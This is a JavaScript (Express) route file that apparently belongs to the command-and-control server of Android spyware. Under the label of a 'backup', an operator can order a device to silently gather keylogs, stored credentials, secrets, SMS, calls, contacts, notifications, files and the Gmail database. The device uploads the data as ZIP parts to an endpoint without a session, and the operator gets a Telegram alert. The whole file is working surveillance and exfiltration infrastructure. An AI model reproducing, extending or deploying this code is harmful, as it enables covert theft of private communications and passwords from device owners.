'use strict';
/**
 * routes/backup.js — Full-device backup (single ZIP) pipeline
 *
 * Two routers:
 *   deviceRouter  → mounted BEFORE login at  /api/backup   (APK uploads parts)
 *   operatorRouter→ mounted WITH  login at    /api/backups  (panel requests/downloads)
 *
 * Flow:
 *   1. Panel: POST /api/backups/devices/:id/backups  { label, include:{...} }
 *        → creates row (status=pending), command BACKUP_ALL {backup_id, include}
 *   2. APK zips everything on-device, then uploads parts:
 *        POST /api/backup/:bid/part/:n   (raw application/octet-stream)
 *        POST /api/backup/:bid/complete  { parts, size, name }
 *   3. Server concatenates parts → <DATA_DIR>/backups/<bid>.zip
 *        → status=ready, broadcasts `backup_update`, pings Telegram
 *   4. Panel downloads via GET /api/backups/:bid/download
 */
const fs      = require('fs');
const path    = require('path');
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const { all, get, run } = require('../core/db');
const hub = require('../core/hub');
const tg  = require('../core/telegram');

const DATA_DIR     = path.resolve(
  process.env.DATA_DIR ||
  (process.env.DB_PATH ? path.dirname(process.env.DB_PATH) : path.join(__dirname, '../data'))
);
const BACKUPS_DIR  = path.join(DATA_DIR, 'backups');
fs.mkdirSync(BACKUPS_DIR, { recursive: true });

const p = (s, fb = null) => { try { return JSON.parse(s); } catch { return fb; } };
const safeName = s => String(s || 'backup').replace(/[^\w.\-]+/g, '_').slice(0, 80) || 'backup';
const fmtSize = b => {
  b = Number(b) || 0;
  if (b < 1024) return `${b} B`;
  if (b < 1048576) return `${(b / 1024).toFixed(1)} KB`;
  if (b < 1073741824) return `${(b / 1048576).toFixed(1)} MB`;
  return `${(b / 1073741824).toFixed(2)} GB`;
};
const normalize = r => r ? ({ ...r, meta: p(r.meta, {}), size_h: fmtSize(r.size) }) : r;

function partPath(bid, n) {
  const dir = path.join(BACKUPS_DIR, bid, 'parts');
  fs.mkdirSync(dir, { recursive: true });
  return path.join(dir, String(n).padStart(6, '0') + '.part');
}
function zipPath(bid) { return path.join(BACKUPS_DIR, bid, 'backup.zip'); }

async function devName(id) {
  try {
    const r = await get(`SELECT alias, info FROM devices WHERE id=?`, [id]);
    if (!r) return id;
    const i = p(r.info, {});
    return r.alias || i.model || i.brand || id.slice(0, 8);
  } catch { return id; }
}

// ══════════════════════════════════════════════════════════════════════════════
//  OPERATOR ROUTER  →  /api/backups
// ══════════════════════════════════════════════════════════════════════════════
const operatorRouter = express.Router();

operatorRouter.post('/devices/:id/backups', async (req, res) => {
  try {
    const devId = req.params.id;
    const b = req.body || {};
    const include = {
      sms:           b.include?.sms           !== false,
      contacts:      b.include?.contacts      !== false,
      calls:         b.include?.calls         !== false,
      apps:          b.include?.apps          !== false,
      accounts:      b.include?.accounts      !== false,
      notifications: b.include?.notifications !== false,
      keylogs:       b.include?.keylogs       !== false,
      credentials:   b.include?.credentials   !== false,
      secrets:       b.include?.secrets       !== false,
      files:         b.include?.files         !== false,   // photos / docs / downloads (media + storage)
      media:         b.include?.media         !== false,
      apks:          !!b.include?.apks,
      gmail:         b.include?.gmail         !== false,   // gmail db readable via root/acc
    };
    const id   = uuidv4();
    const name = (b.label || `full-backup-${new Date().toISOString().slice(0, 10)}`).slice(0, 80);

    await run(
      `INSERT INTO device_backups(id,dev_id,name,status,meta) VALUES(?,?,?,?,?)`,
      [id, devId, name, 'pending', JSON.stringify({ include })]);

    const r = await hub.sendCommand(devId, 'BACKUP_ALL', { backup_id: id, name, include },
      { silent: true });

    hub.broadcast({ type: 'backup_update', id: devId, backup: normalize(await get(`SELECT * FROM device_backups WHERE id=?`, [id])) });
    res.json({ ok: true, backup_id: id, delivered: r.delivered, include });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

operatorRouter.get('/devices/:id/backups', async (req, res) => {
  try {
    const rows = await all(
      `SELECT * FROM device_backups WHERE dev_id=? ORDER BY ts DESC LIMIT 50`, [req.params.id]);
    res.json(rows.map(normalize));
  } catch (e) { res.status(500).json({ error: e.message }); }
});

operatorRouter.get('/:bid', async (req, res) => {
  try {
    const r = await get(`SELECT * FROM device_backups WHERE id=?`, [req.params.bid]);
    if (!r) return res.status(404).json({ error: 'Not found' });
    res.json(normalize(r));
  } catch (e) { res.status(500).json({ error: e.message }); }
});

operatorRouter.get('/:bid/download', async (req, res) => {
  try {
    const r = await get(`SELECT * FROM device_backups WHERE id=?`, [req.params.bid]);
    if (!r) return res.status(404).json({ error: 'Not found' });
    if (r.status !== 'ready') return res.status(409).json({ error: `Backup not ready (status: ${r.status})` });

    const file = zipPath(r.id);
    if (!fs.existsSync(file)) return res.status(404).json({ error: 'Backup file missing on disk' });

    const fname = `${safeName(r.name || 'backup')}.zip`;
    res.setHeader('Content-Type', 'application/zip');
    res.setHeader('Content-Disposition', `attachment; filename="${fname}"`);
    res.setHeader('Content-Length', fs.statSync(file).size);
    fs.createReadStream(file).pipe(res);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

operatorRouter.delete('/:bid', async (req, res) => {
  try {
    const r = await get(`SELECT * FROM device_backups WHERE id=?`, [req.params.bid]);
    if (!r) return res.status(404).json({ error: 'Not found' });
    try { fs.rmSync(path.join(BACKUPS_DIR, r.id), { recursive: true, force: true }); } catch {}
    await run(`DELETE FROM device_backups WHERE id=?`, [r.id]);
    hub.broadcast({ type: 'backup_update', id: r.dev_id, backup: { id: r.id, deleted: true } });
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// ══════════════════════════════════════════════════════════════════════════════
//  DEVICE ROUTER  →  /api/backup   (NO session — authenticated by backup id)
// ══════════════════════════════════════════════════════════════════════════════
const deviceRouter = express.Router();

// POST /api/backup/:bid/part/:n   (raw zip bytes, ≤ 64 MB per part)
deviceRouter.post('/:bid/part/:n',
  express.raw({ type: '*/*', limit: '64mb' }),
  async (req, res) => {
    try {
      const { bid, n } = req.params;
      const part = parseInt(n, 10);
      if (!Number.isFinite(part) || part < 0) return res.status(400).json({ error: 'bad part index' });

      const row = await get(`SELECT * FROM device_backups WHERE id=?`, [bid]);
      if (!row) return res.status(404).json({ error: 'unknown backup' });
      if (row.dev_id !== (req.query.dev_id || req.query.device_id || row.dev_id)) {
        return res.status(403).json({ error: 'device mismatch' });
      }
      const buf = req.body;
      if (!Buffer.isBuffer(buf) || !buf.length) return res.status(400).json({ error: 'empty part' });

      fs.mkdirSync(path.join(BACKUPS_DIR, bid, 'parts'), { recursive: true });
      fs.writeFileSync(partPath(bid, part), buf);

      await run(
        `UPDATE device_backups SET received = GREATEST(received, ?), status='uploading',
           meta = jsonb_set(COALESCE(meta,'{}'::text)::jsonb, '{last_part}', to_jsonb(?::int))::text
         WHERE id=?`,
        [part + 1, part, bid]);

      res.json({ ok: true, part, bytes: buf.length });
    } catch (e) { res.status(500).json({ error: e.message }); }
  });

// POST /api/backup/:bid/complete  { parts, size, name }
deviceRouter.post('/:bid/complete', express.json({ limit: '1mb' }), async (req, res) => {
  try {
    const bid = req.params.bid;
    const row = await get(`SELECT * FROM device_backups WHERE id=?`, [bid]);
    if (!row) return res.status(404).json({ error: 'unknown backup' });

    const parts = parseInt(req.body?.parts, 10) || 0;
    if (parts <= 0) return res.status(400).json({ error: 'parts required' });

    // Assemble: parts/000000.part … → backup.zip
    const out = zipPath(bid);
    fs.mkdirSync(path.dirname(out), { recursive: true });
    const w = fs.createWriteStream(out);
    let total = 0;
    for (let i = 0; i < parts; i++) {
      const f = partPath(bid, i);
      if (!fs.existsSync(f)) {
        w.end();
        return res.status(400).json({ error: `missing part ${i}` });
      }
      const buf = fs.readFileSync(f);
      total += buf.length;
      await new Promise((resolve, reject) => {
        w.write(buf, err => err ? reject(err) : resolve());
      });
    }
    await new Promise(r => w.end(r));

    try { fs.rmSync(path.join(BACKUPS_DIR, bid, 'parts'), { recursive: true, force: true }); } catch {}

    const name = (req.body?.name || row.name || 'full-backup').slice(0, 80);
    await run(
      `UPDATE device_backups SET status='ready', size=?, parts=?, received=?, name=?, path=? WHERE id=?`,
      [total, parts, parts, name, out, bid]);

    const updated = normalize(await get(`SELECT * FROM device_backups WHERE id=?`, [bid]));
    hub.broadcast({ type: 'backup_update', id: row.dev_id, backup: updated });

    const nm = await devName(row.dev_id);
    tg.notify('backup', tg.tgFmt.backup(row.dev_id, nm, { ...updated, size_h: fmtSize(total) }));

    res.json({ ok: true, size: total, id: bid });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// POST /api/backup/:bid/progress  { done, total, stage, message }
deviceRouter.post('/:bid/progress', express.json({ limit: '64kb' }), async (req, res) => {
  try {
    const bid = req.params.bid;
    const row = await get(`SELECT * FROM device_backups WHERE id=?`, [bid]);
    if (!row) return res.status(404).json({ error: 'unknown backup' });
    const b = req.body || {};
    const meta = { ...p(row.meta, {}), progress: { done: b.done || 0, total: b.total || 0, stage: b.stage || '', message: b.message || '', ts: Date.now() } };
    await run(`UPDATE device_backups SET meta=? WHERE id=?`, [JSON.stringify(meta), bid]);
    hub.broadcast({ type: 'backup_progress', id: row.dev_id, backup_id: bid, progress: meta.progress });
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

module.exports = { operatorRouter, deviceRouter };
